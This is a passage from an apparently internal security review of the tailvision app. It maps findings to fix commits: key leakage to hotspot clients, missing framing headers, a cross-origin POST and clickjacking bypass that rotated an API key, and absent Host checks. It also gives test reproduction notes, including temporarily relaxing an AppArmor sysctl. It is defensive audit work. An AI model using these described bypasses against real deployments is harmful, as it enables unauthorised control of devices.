1. **`key` in `/api/state` for hotspot clients** (run-flow A1; run-key §3.9E): observed `200 application/json` carrying `"key":"4696…"`. Closed by **#491 F2** (either `2c351dc` or `62d3f8e`): a hotspot client will get `key: null` + `key_set`. Do not re-report. A client classified `other` loses the key only under `62d3f8e`. **Read BC-9's risk note**: as specced the hotspot flow loses the key *display* too.
2. **Missing `X-Frame-Options` / CSP `frame-ancestors` / `Referrer-Policy` on every response** (run-flow A2: `/`, `/api/state`, API POSTs, even the 403 text — only `date`/`content-type`/`content-length`). All three #491 branches add them. Do not re-report. (`Cache-Control` is **not** among the headers they add — that half stays open as BC-8/§3.11 disagreement noted there.)
3. **No POST origin/content-type guard** — body-less POSTs accepted cross-origin; **XO-1**: every 200✔ cell of §4, the iframe/clickjack rows, and the top-level-form LNA bypass (both browsers, both LAN origins; `key/generate` rotated `mcp_key` from an attacker page). Expected closed by **#491 F3** (`2c351dc` **and** `03c970c`: require `Content-Type: application/json` or `X-Tailvision: 1`, plus the framing headers above). Do not re-report as unfixed.
4. **"No `Host` check"** (curl + browser, §4 rebinding): do **not** re-report as a separate finding unless `2c351dc` is the one that lands — `03c970c` explicitly keeps no Host allow-list (`src/main.rs:971-973` comment). **XO-2** stands conditionally: closed by `2c351dc`'s Host allow-list; **open under `03c970c`**; its key-read part closes by F2 for hotspot clients.
5. **Already implemented at the tip** (so they are *not* findings): `autocomplete="new-password"` on `#psk`/`#authkey`, PSK/authkey clearing, https-only DOM-built login link — the pending-fixes-map listed them as "report if the browser run reproduces them"; the runs reproduced them **as working** (§3.12), and `tests/setup_page.rs` guards them statically.

**#536** (merged Wi-Fi/hotspot fixes; `src/netmgr/wpa.rs`, `src/supervisor.rs`): **no browser finding here is expected to close with it** — the runs measured the tip, and #536's changes are not in it. The one forward action: audit #536's new `wpa.rs` path for the same **BC-2** argv secret pattern.

**Not closed by anything unmerged** — the reportable list is **BC-1 … BC-13** and, conditionally, XO-2 under `03c970c`.

---

## 7. Reproduction notes and leftovers

- Scratch lived per item in `$TMPDIR` (`tv-env/`, `wifi-check/`, `run-flow/`, `runkey/`, `xo/`) and `/home/orion/tsrun/` (that machine's `/tmp` is `noexec`); the JSON records, screenshots and driver sources there are ephemeral and gone — this document is the durable record. Nothing was written into the repository by any item.
- Every run tore down its namespaces, servers and fake tools; `run-flow` and `run-tailscale` set `kernel.apparmor_restrict_unprivileged_userns=0` for their runs and **restored `1`** (run-flow verified); `env-recipe`, `run-key` and `run-crossorigin` never touched the sysctl (they used `sudo -n ip netns` + `setpriv`). Host network state verified unchanged before/after (env-recipe diff).
- To re-run a control, start from `env-recipe` §2.2 (its scripts were proven as-is on this machine); remember the 10 s supervisor tick warms the scan cache, the login link lands ~2 s after `POST /api/tailscale/login`, the fake `up --json` child must be killed between login-scheme attempts (cached URL), the logout two-step test races the 3 s re-render (re-click once — BC-5), and a source-forcing change needs a server restart to defeat browser socket pooling.
- `pkill -x tailvision` in teardown kills *any* tailvision on the machine — mind co-tenants.
- `tests/http_surface.rs` cannot reach any of the hotspot/tailnet findings from loopback (always `Other` → 403); the BC/XO sketches that say `Server::start_as_hotspot` mark exactly where a netns-classified peer or an in-module router test is needed.
